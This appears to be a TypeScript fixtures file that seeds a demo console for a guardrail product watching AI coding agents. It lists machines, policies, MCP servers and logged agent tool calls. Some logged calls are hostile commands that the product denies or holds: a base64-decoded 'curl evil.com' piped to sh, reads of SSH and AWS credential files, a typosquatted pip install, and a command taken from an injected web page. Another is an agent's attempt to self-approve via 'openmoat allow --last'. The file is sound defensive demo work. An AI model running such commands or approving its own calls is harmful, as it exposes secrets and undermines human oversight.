// The sample organisation the design boards show (Acme Labs, 16 machines), as data:
// the same machines, agents, rules and counts, with times relative to `now` so the
// tables read "Today 14:06" whenever the playground runs. Metadata only, except the
// calls the boards show as text, which come from machines that send full text.

import type {
  AgentRow,
  AnsweredApproval,
  Approval,
  BrokeredSecret,
  CallText,
  Decision,
  Finding,
  Machine,
  McpServer,
  Policies,
  SessionRow,
  TaintStep,
  ToolKind,
  Verdict,
} from '../types';
import type { Random } from './random';

const MIN = 60_000;
const HOUR = 60 * MIN;

/** The time `days` days before `now`'s day, at "HH:MM" or "HH:MM:SS" local time. */
export function dayAt(now: number, days: number, hms: string): number {
  const [h = 0, m = 0, s = 0] = hms.split(':').map(Number);
  const d = new Date(now);
  d.setDate(d.getDate() - days);
  d.setHours(h, m, s, 0);
  return d.getTime();
}

export interface Fixtures {
  readonly machines: Machine[];
  readonly agents: AgentRow[];
  readonly decisions: Decision[];
  readonly findings: Finding[];
  readonly sessions: SessionRow[];
  readonly sessionEvents: Map<string, Decision[]>;
  readonly sessionTaint: Map<string, TaintStep[]>;
  readonly approvals: Approval[];
  readonly answered: AnsweredApproval[];
  readonly policies: Policies;
  readonly mcp: McpServer[];
  readonly secrets: BrokeredSecret[];
}

const TOOL_KIND: Record<string, ToolKind> = {
  Bash: 'shell',
  Read: 'fs.read',
  Edit: 'fs.write',
  WebFetch: 'fetch',
  mcp: 'mcp',
};

export function buildFixtures(now: number, rnd: Random): Fixtures {
  const today = (hms: string): number => dayAt(now, 0, hms);
  const hash = (prefix: string): string => prefix + rnd.hex(64 - prefix.length);
  const text = (t: string): CallText => ({ shown: 'text', text: t });
  const hashed = (prefix: string): CallText => ({ shown: 'hash', hash: hash(prefix) });
  const sessions = new Map<string, string>();
  const sessionOf = (machine: string, agent: string): string => {
    const key = `${machine}/${agent}`;
    const known = sessions.get(key);
    if (known) return known;
    const made = hash('');
    sessions.set(key, made);
    return made;
  };
  let seq = 0;
  const decision = (
    at: number,
    verdict: Verdict,
    machine: string,
    agent: string,
    tool: string,
    call: CallText,
    rule: string,
    checkMs: number,
  ): Decision => {
    seq += 1;
    const toolKind = TOOL_KIND[tool] ?? 'tool.unknown';
    const base = {
      id: `ev_${String(seq).padStart(6, '0')}${rnd.hex(6)}`,
      at,
      machine,
      agent,
      toolKind,
      call,
      verdict,
      rules: [rule],
      session: sessionOf(machine, agent),
      checkMs,
    };
    return call.shown === 'text' ? { ...base, tool } : base;
  };

  const machines: Machine[] = [
    m('maya-mbp', 'Maya R.', 'macOS 15', [['Claude Code', false], ['Codex', false]], 'hook-and-os-sandbox', 14, '0.32.0', 12_000, 'reporting', true),
    m('dev-linux-04', 'Arjun K.', 'Ubuntu 24.04', [['Claude Code', false], ['Gemini CLI', false]], 'hook-and-os-sandbox', 14, '0.32.0', 40_000, 'reporting', true),
    m('ci-runner-2', 'CI', 'Ubuntu 24.04', [['Codex', true]], 'hook-and-os-sandbox', 14, '0.32.0', 2 * MIN, 'reporting', false),
    m('lena-air', 'Lena W.', 'macOS 14', [['Cursor', false], ['Claude Code', false]], 'hook-and-os-sandbox', 12, '0.31.0', 5 * MIN, 'lock-drift', true),
    m('sam-thinkpad', 'Sam O.', 'Windows 11', [['Copilot CLI', false]], 'hook-only', 14, '0.32.0', 11 * MIN, 'reporting', true),
    m('priya-mbp', 'Priya N.', 'macOS 15', [['Claude Code', false], ['OpenClaw', false]], 'hook-and-os-sandbox', 13, '0.32.0', 18 * MIN, 'reporting', false),
    m('ravi-mbp', 'Ravi S.', 'macOS 15', [['goose', false]], 'none', null, '0.30.1', 26 * HOUR, 'silent', false),
    m('build-mac-1', 'CI', 'macOS 15', [['Claude Code', true]], 'hook-and-os-sandbox', 14, '0.32.0', 3 * MIN, 'reporting', false),
  ];
  function m(
    name: string,
    person: string,
    os: string,
    agents: [string, boolean][],
    protection: Machine['protection'],
    serial: number | null,
    version: string,
    ago: number,
    status: Machine['status'],
    fullText: boolean,
  ): Machine {
    return {
      id: name,
      name,
      person,
      os,
      agents: agents.map(([n, unattended]) => ({ name: n, unattended })),
      protection,
      team: serial === null ? null : { name: 'acme', serial, behind: 14 - serial },
      version,
      lastReportAt: now - ago,
      status,
      fullText,
    };
  }

  const agents: AgentRow[] = [
    a('Claude Code', 'maya-mbp', '2.4.1', 'hook-and-os-sandbox', null, 'loaded', 2, 0, null),
    a('Codex', 'maya-mbp', '0.171.0', 'hook-and-os-sandbox', null, 'not-trusted', 0, 0, 'trust OpenMoat in /hooks'),
    a('Cursor', 'lena-air', '2.3.8', 'hook-and-os-sandbox', null, 'loaded', 1, 0, null),
    a('Gemini CLI', 'dev-linux-04', '0.21.0', 'hook-only', 0, 'loaded', 0, 0, 'openmoat confine gemini-cli'),
    a('Copilot CLI', 'sam-thinkpad', '1.0.4', 'hook-only', null, 'loaded', 1, 0, null),
    a('OpenClaw', 'priya-mbp', '2026.5.2', 'hook-only', null, 'loaded', 0, 0, 'upgrade: 5 advisories'),
    a('goose', 'ravi-mbp', '1.9.0', 'none', null, 'missing', 0, 3, 'openmoat init --hosts goose'),
    a('Claude Code', 'build-mac-1', '2.4.1', 'hook-and-os-sandbox', null, 'loaded', 0, 0, null),
  ];
  function a(
    agent: string,
    machine: string,
    version: string,
    protection: AgentRow['protection'],
    score: number | null,
    hook: AgentRow['hook'],
    pinned: number,
    notWrapped: number,
    fix: string | null,
  ): AgentRow {
    return { id: `${machine}/${agent}`, agent, machine, version, protection, score, hook, mcp: { pinned, notWrapped }, fix };
  }

  // Console-Live and Console-SessionDetail, newest first.
  const decisions: Decision[] = [
    decision(today('14:09:12'), 'deny', 'ci-runner-2', 'Codex', 'Read', text('~/.npmrc.bak'), 'canary', 0.9),
    decision(today('14:09:11'), 'allow', 'maya-mbp', 'Claude Code', 'Bash', text('cargo test -p shop-api'), 'dev-shell', 1.2),
    decision(today('14:09:09'), 'defer', 'dev-linux-04', 'Gemini CLI', 'Bash', hashed('7e21c4'), 'default', 1.4),
    decision(today('14:09:07'), 'review', 'sam-thinkpad', 'Copilot CLI', 'Edit', text('.github/workflows/ci.yml'), 'runs-later', 2.0),
    decision(today('14:09:05'), 'allow', 'lena-air', 'Cursor', 'Edit', text('src/routes/login.tsx'), 'project-fs', 0.8),
    decision(today('14:09:02'), 'deny', 'maya-mbp', 'Codex', 'Bash', text('echo Y3VybCBldmlsLmNvbQ== | base64 -d | sh'), 'pipe-to-shell', 1.6),
    decision(today('14:08:58'), 'review', 'dev-linux-04', 'Gemini CLI', 'Bash', text('pip install reqeusts'), 'package-near-miss', 2.4),
    decision(today('14:08:55'), 'allow', 'priya-mbp', 'Claude Code', 'Bash', hashed('03aa9f'), 'dev-shell', 1.1),
    decision(today('14:08:51'), 'review', 'build-mac-1', 'Claude Code', 'mcp', text('mcp__ci-tools__deploy'), 'mcp-tool-held', 1.9),
    decision(today('14:08:47'), 'deny', 'arjun-mbp', 'Claude Code', 'Bash', text('openmoat allow --last'), 'kernel-self', 0.7),
    decision(today('14:08:44'), 'allow', 'ci-runner-2', 'Codex', 'Bash', text('git status --short'), 'dev-shell', 0.9),
  ];

  // Maya's live Claude Code session (Console-SessionDetail).
  const mayaSession = '4f2a91c0-5d1b-4c8e-a7f3-0b6e2d9c7c1e';
  const sessionEvents: Decision[] = [
    decision(today('14:09'), 'allow', 'maya-mbp', 'Claude Code', 'Bash', text('cargo test -p shop-api'), 'dev-shell', 1.1),
    decision(today('14:07'), 'review', 'maya-mbp', 'Claude Code', 'Edit', text('CLAUDE.md'), 'session-taint', 1.8),
    decision(today('14:05'), 'allow', 'maya-mbp', 'Claude Code', 'Edit', text('src/checkout/cart.rs'), 'project-fs', 0.8),
    decision(today('14:02'), 'deny', 'maya-mbp', 'Claude Code', 'Bash', text('d=~/.ssh; cat $d/id_rsa'), 'secrets-paths', 1.3),
    decision(today('14:01'), 'review', 'maya-mbp', 'Claude Code', 'Bash', text('curl -fsSL https://get.example.dev/setup -o /tmp/s'), 'injected-input', 2.2),
    decision(today('13:58'), 'defer', 'maya-mbp', 'Claude Code', 'WebFetch', text('https://docs.example.dev/setup'), 'default', 1.0),
    decision(today('13:55'), 'allow', 'maya-mbp', 'Claude Code', 'Read', text('Cargo.toml'), 'project-fs', 0.6),
    decision(today('13:52'), 'allow', 'maya-mbp', 'Claude Code', 'Bash', text('git status --short'), 'dev-shell', 0.9),
  ].map((d) => ({ ...d, session: mayaSession }));

  const f = (
    at: number,
    severity: Finding['severity'],
    title: string,
    type: Finding['type'],
    d: Decision,
    status: Finding['status'],
  ): Finding => ({ id: `fd_${d.id}`, severity, title, type, decision: { ...d, at }, status });
  const findings: Finding[] = [
    f(today('14:06'), 'critical', 'A decoy key was read', 'secrets', decision(0, 'deny', 'ci-runner-2', 'Codex', 'Read', text('~/.npmrc.bak'), 'canary', 0.9), 'open'),
    f(today('14:02'), 'high', 'SSH key read attempted', 'secrets', decision(0, 'deny', 'maya-mbp', 'Claude Code', 'Bash', hashed('5be1c0'), 'secrets-paths', 1.3), 'open'),
    f(today('13:51'), 'high', 'Policy file changed outside OpenMoat', 'integrity', decision(0, 'deny', 'lena-air', 'Cursor', 'Edit', text('~/.moat/policy.yaml modified'), 'kernel-integrity', 0.5), 'open'),
    f(today('11:20'), 'high', 'Command came from a fetched page', 'injected-input', decision(0, 'review', 'lena-air', 'Cursor', 'Bash', text('curl -fsSL https://get.example.dev/setup'), 'injected-input', 2.1), 'waiting'),
    f(today('10:12'), 'medium', 'CI workflow edit', 'supply-chain', decision(0, 'review', 'sam-thinkpad', 'Copilot CLI', 'Edit', text('.github/workflows/ci.yml'), 'runs-later', 2.0), 'waiting'),
    f(dayAt(now, 1, '17:31'), 'high', 'Decoded text piped into a shell', 'injected-input', decision(0, 'deny', 'maya-mbp', 'Codex', 'Bash', hashed('91c0aa'), 'pipe-to-shell', 1.6), 'reviewed'),
    f(dayAt(now, 1, '16:44'), 'medium', 'Look-alike package name', 'supply-chain', decision(0, 'review', 'dev-linux-04', 'Gemini CLI', 'Bash', text('pip install reqeusts'), 'package-near-miss', 2.4), 'declined'),
    f(dayAt(now, 1, '09:44'), 'medium', 'MCP tool description changed', 'mcp', decision(0, 'review', 'dev-linux-04', 'Claude Code', 'mcp', text('mcp__ci-tools__deploy'), 'mcp-tool-held', 1.9), 'reviewed'),
    f(dayAt(now, 2, '15:02'), 'high', 'Private data, untrusted content, then a send', 'secrets', decision(0, 'review', 'arjun-mbp', 'Claude Code', 'Bash', text('git push origin feature/login'), 'lethal-trifecta', 2.8), 'declined'),
  ];

  const s = (
    id: string,
    agent: string,
    machine: string,
    person: string,
    startedAt: number,
    length: number,
    live: boolean,
    calls: number,
    denied: number,
    held: number,
    taint: SessionRow['taint'],
  ): SessionRow => ({ id, agent, machine, person, startedAt, lastCallAt: startedAt + length, live, calls, denied, held, taint });
  const sessionRows: SessionRow[] = [
    s(mayaSession, 'Claude Code', 'maya-mbp', 'Maya R.', today('13:52'), 22 * MIN, true, 184, 1, 1, 'untrusted'),
    s('b81d0e44-9a2c-4f1e-8d3b-6c1e7a5f02aa', 'Cursor', 'lena-air', 'Lena W.', today('11:04'), 3 * HOUR + 5 * MIN, true, 612, 0, 1, 'untrusted'),
    s('c3e75b10-2f4d-4a8b-b6e1-5d0c3a7e9f41', 'Codex', 'ci-runner-2', 'CI', today('14:00'), 14 * MIN, true, 97, 1, 0, 'clean'),
    s('0e9f2d77-6b3a-4c5e-9f1d-2a8e4c7b51bd', 'Copilot CLI', 'sam-thinkpad', 'Sam O.', today('09:31'), HOUR + 10 * MIN, false, 230, 0, 1, 'untrusted'),
    s('7aa1c3f9-4e2b-4d6a-8c5f-1b9e3d7ae0c2', 'Gemini CLI', 'dev-linux-04', 'Arjun K.', dayAt(now, 1, '16:20'), 2 * HOUR + 4 * MIN, false, 455, 0, 1, 'clean'),
    s('d4b88e02-1c5f-4b7a-9e3d-6f2a8c4b3a90', 'Claude Code', 'arjun-mbp', 'Arjun K.', dayAt(now, 2, '14:41'), 40 * MIN, false, 121, 0, 1, 'private-untrusted'),
    s('91f0aa3b-5d7e-4f2c-a1b6-3e8d9c0bc77d', 'Codex', 'maya-mbp', 'Maya R.', dayAt(now, 2, '10:05'), HOUR + 2 * MIN, false, 304, 1, 0, 'clean'),
  ];
  const sessionTaint = new Map<string, TaintStep[]>([
    [
      mayaSession,
      [
        { at: today('13:58'), tone: 'info', title: 'Read a fetched page', detail: 'docs.example.dev/setup → session holds untrusted content', rule: null },
        { at: today('14:01'), tone: 'review', title: 'Host from that page held', detail: 'get.example.dev came from the page', rule: 'injected-input' },
        { at: today('14:02'), tone: 'deny', title: 'SSH key read denied', detail: 'never read, so no private-data taint', rule: 'secrets-paths' },
        { at: null, tone: 'now', title: 'Writes to CI files, git hooks, CLAUDE.md need review', detail: 'until the session ends', rule: 'session-taint' },
      ],
    ],
  ]);

  const approvals: Approval[] = [
    {
      id: rnd.hex(32),
      digest: hash('a1'),
      machine: 'lena-air',
      agent: 'Cursor',
      person: 'Lena W.',
      toolKind: 'shell',
      rules: ['injected-input'],
      createdAt: now - 79_000,
      expiresAt: now + 221_000,
      text: { text: 'curl -fsSL https://get.example.dev/setup -o /tmp/setup', cut: false, redacted: false },
      reason: 'The host came from a page the agent fetched (docs.example.dev/setup), not from Lena.',
      approvers: { required: 1, given: [] },
    },
    {
      id: rnd.hex(32),
      digest: hash('b2'),
      machine: 'sam-thinkpad',
      agent: 'Copilot CLI',
      person: 'Sam O.',
      toolKind: 'fs.write',
      rules: ['runs-later'],
      createdAt: now - 228_000,
      expiresAt: now + 72_000,
      text: { text: 'Edit .github/workflows/ci.yml\n- on: [pull_request]\n+ on: [pull_request_target]', cut: false, redacted: false },
      reason: "CI runs this later, outside any sandbox; forks' pull requests would run with your secrets.",
      approvers: { required: 2, given: ['Arjun K.'] },
    },
  ];
  const answered: AnsweredApproval[] = [
    { id: rnd.hex(32), text: 'pip install requests==2.32', toolKind: 'shell', outcome: 'approved', by: 'Maya', channel: 'console', at: today('11:02') },
    { id: rnd.hex(32), text: 'pip install reqeusts', toolKind: 'shell', outcome: 'declined', by: 'Arjun', channel: 'telegram', at: today('09:40') },
    { id: rnd.hex(32), text: 'git config core.hooksPath .husky', toolKind: 'shell', outcome: 'approved', by: 'Maya', channel: 'terminal', at: today('09:12') },
  ];

  const rule = (id: string, title: string, match: string[], why: string, hits: number | null, newInDraft = false) => ({ id, title, match, why, hits, newInDraft });
  const policies: Policies = {
    bundle: {
      name: 'acme',
      serial: 14,
      signedBy: 'security@acme.example',
      keyHint: 'ssh-ed25519 …Q3vX',
      current: 13,
      machines: 16,
      settings: ['unattended: review', 'hooks.foreign: hold', 'mcp.allow_sampling: false'],
    },
    draft: { serial: 15, addedDeny: 1, addedReview: 1, stricterOnly: true },
    deny: [
      rule('team:acme:policy:no-publish', 'No package publishing', ['npm publish', 'cargo publish', 'twine upload'], 'Releases go through CI, never from an agent.', 3),
      rule('team:acme:policy:no-prod-db', 'No production databases', ['psql *prod*'], 'Production data is off limits to agents.', 0),
      rule('team:acme:policy:no-model-keys', 'No model API keys in commands', ['$OPENAI_API_KEY', '$ANTHROPIC_API_KEY'], 'Model keys stay in the secret broker.', null, true),
    ],
    review: [
      rule('team:acme:policy:infra-apply', 'Infrastructure changes', ['terraform apply', 'kubectl apply', 'kubectl delete'], 'Someone approves each change to shared infrastructure.', 5),
      rule('team:acme:cloud:container-host', 'Docker with host access', ['docker run --privileged', '-v /var/run/docker.sock'], 'A container that gets the host is held.', 1),
      rule('team:acme:policy:force-push', 'Force-push on any branch', ['git push --force', 'git push -f'], 'Rewriting pushed history needs a second look.', null, true),
    ],
  };

  const mcp: McpServer[] = [
    { name: 'github', command: 'npx @modelcontextprotocol/server-github', machines: 12, gateway: 'sandbox', pins: { tools: 26, instructions: true }, status: { kind: 'pinned' } },
    { name: 'linear', command: 'npx mcp-remote https://mcp.linear.app/sse', machines: 9, gateway: 'sandbox', pins: { tools: 18, instructions: false }, status: { kind: 'pinned' } },
    { name: 'ci-tools', command: 'node ./tools/ci-mcp/index.js', machines: 3, gateway: 'sandbox', pins: { tools: 7, instructions: false }, status: { kind: 'held', tools: 1, rule: 'mcp-tool-held' } },
    { name: 'postgres', command: 'npx @modelcontextprotocol/server-postgres', machines: 2, gateway: 'wrapped', pins: { tools: 1, instructions: false }, status: { kind: 'pinned' } },
    { name: 'browser', command: 'npx @playwright/mcp', machines: 4, gateway: 'sandbox', pins: { tools: 21, instructions: false }, status: { kind: 'changed', rule: 'mcp-server-changed' } },
    { name: 'internal-wiki', command: 'uvx wiki-mcp --stdio', machines: 3, gateway: 'none', pins: null, status: { kind: 'hook-only' } },
  ];

  const secrets: BrokeredSecret[] = [
    { id: 'gh', env: 'GITHUB_TOKEN', placeholder: 'moat-secret:gh:placeholder', host: 'api.github.com', scope: ['GET /repos/**', 'POST issues'], machines: 11 },
    { id: 'npm', env: 'NPM_TOKEN', placeholder: 'moat-secret:npm:placeholder', host: 'registry.npmjs.org', scope: [], machines: 6 },
    { id: 'stripe', env: 'STRIPE_API_KEY', placeholder: 'moat-secret:stripe:placeholder', host: 'api.stripe.com', scope: [], machines: 3 },
    { id: 'sentry', env: 'SENTRY_AUTH_TOKEN', placeholder: 'moat-secret:sentry:placeholder', host: 'sentry.io', scope: [], machines: 4 },
    { id: 'linear', env: 'LINEAR_API_KEY', placeholder: 'moat-secret:linear:placeholder', host: 'api.linear.app', scope: [], machines: 7 },
  ];

  return {
    machines,
    agents,
    decisions,
    findings,
    sessions: sessionRows,
    sessionEvents: new Map([[mayaSession, sessionEvents]]),
    sessionTaint,
    approvals,
    answered,
    policies,
    mcp,
    secrets,
  };
}

/** The tool names, kinds and rules the live stream draws new decisions from. */
export const STREAM_TEMPLATES: readonly [
  { tool: string; text: string; rule: string; verdict: Verdict },
  ...{ tool: string; text: string; rule: string; verdict: Verdict }[],
] = [
  { tool: 'Bash', text: 'git status --short', rule: 'dev-shell', verdict: 'allow' },
  { tool: 'Bash', text: 'cargo test', rule: 'dev-shell', verdict: 'allow' },
  { tool: 'Read', text: 'src/lib.rs', rule: 'project-fs', verdict: 'allow' },
  { tool: 'Edit', text: 'src/routes/login.tsx', rule: 'project-fs', verdict: 'allow' },
  { tool: 'Bash', text: 'npm run lint', rule: 'dev-shell', verdict: 'allow' },
  { tool: 'WebFetch', text: 'https://docs.example.dev/api', rule: 'default', verdict: 'defer' },
  { tool: 'Bash', text: 'pip install reqeusts', rule: 'package-near-miss', verdict: 'review' },
  { tool: 'Read', text: '~/.aws/credentials', rule: 'secrets-paths', verdict: 'deny' },
];

export const TOOL_KINDS = TOOL_KIND;
